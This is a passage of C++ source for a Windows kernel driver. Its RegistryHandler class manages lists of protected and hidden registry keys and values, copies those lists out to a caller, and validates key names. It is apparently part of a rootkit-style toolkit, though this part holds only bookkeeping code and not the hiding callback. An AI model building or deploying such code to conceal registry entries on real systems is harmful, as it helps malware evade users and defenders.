		RegItem* entry = FindListEntry<RegistryEntryList, RegItem, const IoctlRegItem&>(valuesList.Protected, item, finder);

		if (!entry)
			return false;
		return RemoveListEntry<RegistryEntryList, RegItem>(&valuesList.Protected, entry);
	}
	case RegItemType::HiddenValue: {
		if (!IsValidValue(item.ValueName))
			return false;
		auto finder = [](_In_ const RegItem* entry, _In_ const IoctlRegItem& currentItem) {
			return _wcsicmp(entry->KeyPath, currentItem.KeyPath) == 0 &&
				_wcsicmp(entry->ValueName, currentItem.ValueName) == 0;
			};
		RegItem* entry = FindListEntry<RegistryEntryList, RegItem, const IoctlRegItem&>(valuesList.Hidden, item, finder);

		if (!entry)
			return false;
		return RemoveListEntry<RegistryEntryList, RegItem>(&valuesList.Hidden, entry);
	}
	default:
		return false;
	}
}

/*
* Description:
* ClearRegItem is responsible for clearing an array of registry items.
*
* Parameters:
* @regType [RegItemType] -- Type of the registry item to clear.
*
* Returns:
* There is no return value.
*/
_IRQL_requires_max_(APC_LEVEL)
void RegistryHandler::ClearRegistryList(_In_ RegItemType registryItemType) {
	switch (registryItemType) {
	case RegItemType::ProtectedKey:
		ClearList<RegistryEntryList, RegItem>(&this->keysList.Protected);
		break;
	case RegItemType::HiddenKey:
		ClearList<RegistryEntryList, RegItem>(&this->keysList.Hidden);
		break;
	case RegItemType::ProtectedValue:
		ClearList<RegistryEntryList, RegItem>(&this->valuesList.Protected);
		break;
	case RegItemType::HiddenValue:
		ClearList<RegistryEntryList, RegItem>(&this->valuesList.Hidden);
		break;
	case RegItemType::All:
		ClearList<RegistryEntryList, RegItem>(&this->keysList.Protected);
		ClearList<RegistryEntryList, RegItem>(&this->keysList.Hidden);
		ClearList<RegistryEntryList, RegItem>(&this->valuesList.Protected);
		ClearList<RegistryEntryList, RegItem>(&this->valuesList.Hidden);
		break;
	default:
		break;
	}
}

/*
* Description:
* ListRegistryItems is responsible for listing the registry items of a specific type.
*
* Parameters:
* @list	  [_Inout_ IoctlRegistryList*] -- Registry list to fill.
*
* Returns:
* @bool								   -- Whether successfully got or not.
*/
_IRQL_requires_max_(APC_LEVEL)
bool RegistryHandler::ListRegistryItems(_Inout_ IoctlRegistryList* list, _In_ KPROCESSOR_MODE outputMode) {
	PLIST_ENTRY currentEntry = nullptr;
	SIZE_T count = 0;
	RegItem* item = nullptr;
	RegistryEntryList* registryList = nullptr;

	if (!list)
		return false;

	switch (list->Type) {
		case RegItemType::ProtectedKey:
			registryList = &this->keysList.Protected;
			break;
		case RegItemType::HiddenKey:
			registryList = &this->keysList.Hidden;
			break;
		case RegItemType::ProtectedValue:
			registryList = &this->valuesList.Protected;
			break;
		case RegItemType::HiddenValue:
			registryList = &this->valuesList.Hidden;
			break;
		default:
			return false;
	}
	 
	AutoLock locker(registryList->Lock);

	if (registryList->Count == 0) {
		list->Count = 0;
		return true;
	}
	if (list->Count != registryList->Count) {
		list->Count = registryList->Count;
		return true;
	}
	MemoryGuard listGuard(list->Items, static_cast<ULONG>(sizeof(IoctlRegItem) * registryList->Count), outputMode);

	if (!listGuard.IsValid())
		return false;
	currentEntry = registryList->Items;

	while (currentEntry->Flink != registryList->Items && count < registryList->Count) {
		currentEntry = currentEntry->Flink;
		item = CONTAINING_RECORD(currentEntry, RegItem, Entry);

		if (item) {
			IoctlRegItem output{};
			output.Type = item->Type;
			if (wcscpy_s(output.KeyPath, REG_KEY_LEN, item->KeyPath) != 0)
				return false;

			if (list->Type == RegItemType::ProtectedValue || list->Type == RegItemType::HiddenValue) {
				if (wcscpy_s(output.ValueName, REG_VALUE_LEN, item->ValueName) != 0)
					return false;
			}
			if (!NT_SUCCESS(WriteProcessMemory(&output, PsGetCurrentProcess(),
				&list->Items[count], sizeof(output), KernelMode, false, false)))
				return false;
		}
		count++;
	}

	return true;
}

/*
* Description:
* GetKeyObject is responsible for getting the key object from the info object.
* 
* Parameters:
* @infoObject [_In_ PVOID]				  -- Info object from the registry operation.
* @keyPath	  [_Inout_ PCUNICODE_STRING*] -- The key path will be written there.
* 
* Returns:
* @bool									  -- Whether successfully got or not.
*/
_IRQL_requires_(PASSIVE_LEVEL)
bool RegistryHandler::GetKeyObject(_In_ PVOID infoObject, _Inout_ PCUNICODE_STRING* keyPath) {
	NTSTATUS status = STATUS_SUCCESS;

	if (!infoObject || !IsValidKmMemory(reinterpret_cast<ULONG64>(infoObject)))
		return false;

	if (regCookie.QuadPart == 0)
		return false;

	__try {
		status = CmCallbackGetKeyObjectIDEx(&regCookie, infoObject, nullptr, keyPath, 0);
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		return false;
	}

	if (!NT_SUCCESS(status)) {
		if (keyPath)
			CmCallbackReleaseKeyObjectIDEx(*keyPath);
		return false;
	}
	return true;
}

_IRQL_requires_max_(DISPATCH_LEVEL)
bool RegistryHandler::IsValidKey(_In_ const UNICODE_STRING* key) const {
	return key->Buffer && key->Length > 0 && key->Length <= key->MaximumLength && 
		key->Length / sizeof(wchar_t) < REG_KEY_LEN && IsValidKmMemory(reinterpret_cast<ULONG64>(key->Buffer));
}

_IRQL_requires_max_(DISPATCH_LEVEL)
bool RegistryHandler::IsValidKey(_In_ const wchar_t* key) const {
	size_t keyLength = wcslen(key);
	return key && keyLength > 0 && keyLength < REG_KEY_LEN;
}

_IRQL_requires_max_(DISPATCH_LEVEL)
bool RegistryHandler::IsValidValue(_In_ const UNICODE_STRING* value) const {
	return value->Buffer && value->Length > 0 && value->Length <= value->MaximumLength && 
		value->Length / sizeof(wchar_t) < REG_VALUE_LEN && 
		IsValidKmMemory(reinterpret_cast<ULONG64>(value->Buffer));
}

_IRQL_requires_max_(DISPATCH_LEVEL)
bool RegistryHandler::IsValidValue(_In_ const wchar_t* value) const {
	size_t valueLength = wcslen(value);
	return value && valueLength > 0 && valueLength < REG_VALUE_LEN;
}
